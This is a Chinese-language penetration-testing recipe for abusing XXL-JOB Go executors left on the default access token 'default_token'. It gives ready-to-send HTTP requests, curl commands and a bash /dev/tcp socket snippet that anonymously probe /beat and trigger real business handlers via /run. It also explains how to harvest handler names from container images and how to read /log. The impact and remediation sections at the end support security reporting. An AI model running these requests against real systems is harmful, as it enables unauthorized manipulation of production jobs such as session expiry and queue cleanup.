# XXL-JOB 执行器（Go 版）default_token 未授权触发真实任务

## 0. 背景与定位

XXL-JOB 有两侧，判据完全不同，别混：

| 侧 | 典型端口/路径 | 默认凭据面 | 能做什么 |
|---|---|---|---|
| 调度中心 admin | 8080 `/xxl-job-admin/login`、`/api/registry`、`/jobinfo/trigger` | 默认口令 admin/123456；默认 accessToken default_token | 后台接管、伪造执行器注册、SSRF 触发 /run |
| **执行器 executor（本条）** | **9999 `/beat` `/run` `/log` `/kill`** | **请求头 XXL-JOB-ACCESS-TOKEN 默认 default_token** | **匿名触发该执行器已注册的真实业务 handler** |

Go 版执行器（`xxl-job-executor-go`）内嵌 HTTP server，只做 accessToken 比对，不做来源 IP / 身份校验。部署常直接沿用框架默认 `default_token`。

## 1. 前置条件

- 能访问 `<EXECUTOR_IP>:9999`（同 VPC、同 k8s 节点网络、或从已控 Pod / 跳板出站）。
  无直连路由时在 Pod 内用 `bash /dev/tcp` 手搓 HTTP/1.0（见第 5 节）。
- 执行器 accessToken 未改（=`default_token`）。
- 知道至少一个真实注册的 handler 名（见第 2 节）。
- 执行机若有系统代理，**必须** `curl --noproxy '*'`；走代理会拿到代理页造成假 200。

## 2. handler 名从哪来

三种取法，按成本从低到高：

1. **镜像/二进制 strings**（最有效，零接触目标）：拿到执行器所属产品的容器镜像层（如 ECR/GCR/DockerHub 公开或已授权拉取），解包 app 二进制后
   ```bash
   strings app | grep -E '^job\.[a-z0-9._]+$' | sort -u
   ```
   Go 版注册名多为 `job.<模块>.<动作>` 形式，例如
   `job.conversation.expire`、`job.visitor.no.response`、
   `job.visitor.queue.assign`、`job.visitor.queue.offline.clean`。
2. 已在调度中心后台（默认口令 / 会话）→ `/xxl-job-admin/jobinfo` 列表里的 JobHandler 列。
3. 盲猜业务词（`expire` / `clean` / `assign` / `report` / `sync`），用 `Task not registered` 做负控筛，注意频率。

## 3. 探活：/beat

```
POST /beat HTTP/1.1
Host: <EXECUTOR_IP>:9999
XXL-JOB-ACCESS-TOKEN: default_token
Content-Length: 0
```

- 命中：`HTTP/1.1 200 OK` + `{"code":200,"msg":""}`
- token 不对/缺失：返回 token 校验失败（说明 accessToken 已改，本条路线作废）
- 连不上 / 404 / HTML：不是执行器或不在 9999

curl 等价：
```bash
curl -sS --noproxy '*' -i -X POST -H 'XXL-JOB-ACCESS-TOKEN: default_token' \
  http://<EXECUTOR_IP>:9999/beat
```

## 4. 真触发：/run（含真假分叉）

**4.1 用真实 handler 名**

```
POST /run HTTP/1.1
Host: <EXECUTOR_IP>:9999
XXL-JOB-ACCESS-TOKEN: default_token
Content-Type: application/json

{"jobId":1,"executorHandler":"job.conversation.expire","executorParams":"zzprobe","glueType":"BEAN","logId":599221,"logDateTime":1795100000000,"broadcastIndex":0,"broadcastTotal":1}
```

→ `HTTP/1.1 200 OK` + `{"code":200,"msg":""}`

字段含义：`jobId` 任意（执行器不校验与调度中心的一致性）；`logId` 自选，后续取日志用；`logDateTime` 毫秒时间戳；`broadcastIndex=0/broadcastTotal=1` 表示单机执行；`executorParams` 会原样传给 handler（本例传了个标记串，便于在业务侧确认触发）。

**4.2 负控（必做，否则 200 不能定性）**

把 `executorHandler` 换成随机名，其余不变：

```
{"jobId":1,"executorHandler":"not_exist_handler","executorParams":"zzprobe","glueType":"BEAN","logId":1,"logDateTime":1795100000000,"broadcastIndex":0,"broadcastTotal":1}
```

→ `HTTP/1.1 200 OK`
`[{"executeResult":{"code":500,"msg":"Task not registered"},"handleCode":500}]`

**判据：真名回 `{"code":200,"msg":""}`、假名回 `Task not registered`，两者同时成立 = 确实匿名触发了已注册的真实业务任务。**
只看到 200 就下结论是常见误判（执行器对未知情况也可能外层 200）。

## 5. 无路由时的 Pod 内手搓（bash /dev/tcp）

```bash
exec 3<>/dev/tcp/<EXECUTOR_IP>/9999
printf 'POST /run HTTP/1.1\r\nHost: <EXECUTOR_IP>:9999\r\nXXL-JOB-ACCESS-TOKEN: default_token\r\nContent-Type: application/json\r\nContent-Length: 191\r\nConnection: close\r\n\r\n%s' \
'{"jobId":1,"executorHandler":"job.conversation.expire","executorParams":"zzprobe","glueType":"BEAN","logId":599221,"logDateTime":1795100000000,"broadcastIndex":0,"broadcastTotal":1}' >&3
cat <&3
exec 3<&-
```
注意 Content-Length 必须与实际 body 字节数一致，否则执行器读不全 body 直接报错。

## 6. 取日志 / 判定利用上限

```
POST /log HTTP/1.1
Host: <EXECUTOR_IP>:9999
XXL-JOB-ACCESS-TOKEN: default_token
Content-Type: application/json

{"logId":599221,"fromLineNum":1}
```

返回（本例，未配置 LogHandler）：
```json
{"code":200,"content":{"fromLineNum":1,"toLineNum":2,
 "logContent":"这是日志默认返回，说明没有设置LogHandler","isEnd":true}}
```

判定：
- 出现上述框架默认文案、**没有业务 stdout** → 该执行器无 LogHandler，`/log` 读不到执行输出；
- go 版执行器**忽略 glueType**，只按 `executorHandler` 分发已编译注册的 bean，不能像 Java 版那样投递 GLUE(shell/python) 代码；
- 因此本路线定性止于「非预期触发真实业务任务 / 业务逻辑操纵」，**不要写成 RCE**。
  升级条件仅两种：能确认某个 handler 本身以 shell/脚本方式执行参数；或从执行器所在容器的其他面（配置泄露、挂载、镜像）另起一条链。

## 7. 失败原因对照表

| 现象 | 原因 |
|---|---|
| token 校验失败 | accessToken 已改 / 头名写错（必须是 `XXL-JOB-ACCESS-TOKEN`） |
| 200 但 body 是代理页或 HTML | 走了系统代理，加 `--noproxy '*'` |
| 返回 `Task not registered` | handler 名不对（不是 token 问题）；回镜像 strings 重取 |
| 返回 JSON 对象而非数组 | 打到了调度中心 8080 的 API，不是执行器 9999 |
| 连接超时 / RST | 不在 VPC 内 / 安全组只放行调度中心；换 Pod 内出站 |
| 200 但业务无任何反应 | handler 是幂等空跑（如队列已空），换有副作用的 handler 或换 executorParams 触发条件 |

## 8. 影响与报告口径

- 定性：非预期任务触发 / 业务逻辑操纵（unauthorized，high）。
- 实际能力：匿名者可反复触发会话过期检查、无响应检查、队列分配、离线队列清理等真实定时任务；对队列类任务可造成访客分配错乱、离线队列被提前清理、会话被提前置过期等业务侧影响，并泄露 handler 名与执行器拓扑。
- 修复：`xxl.job.executor.accessToken` 改为强随机值并与调度中心一致；执行器 9999 只对调度中心/网关放行，禁止跨命名空间直连。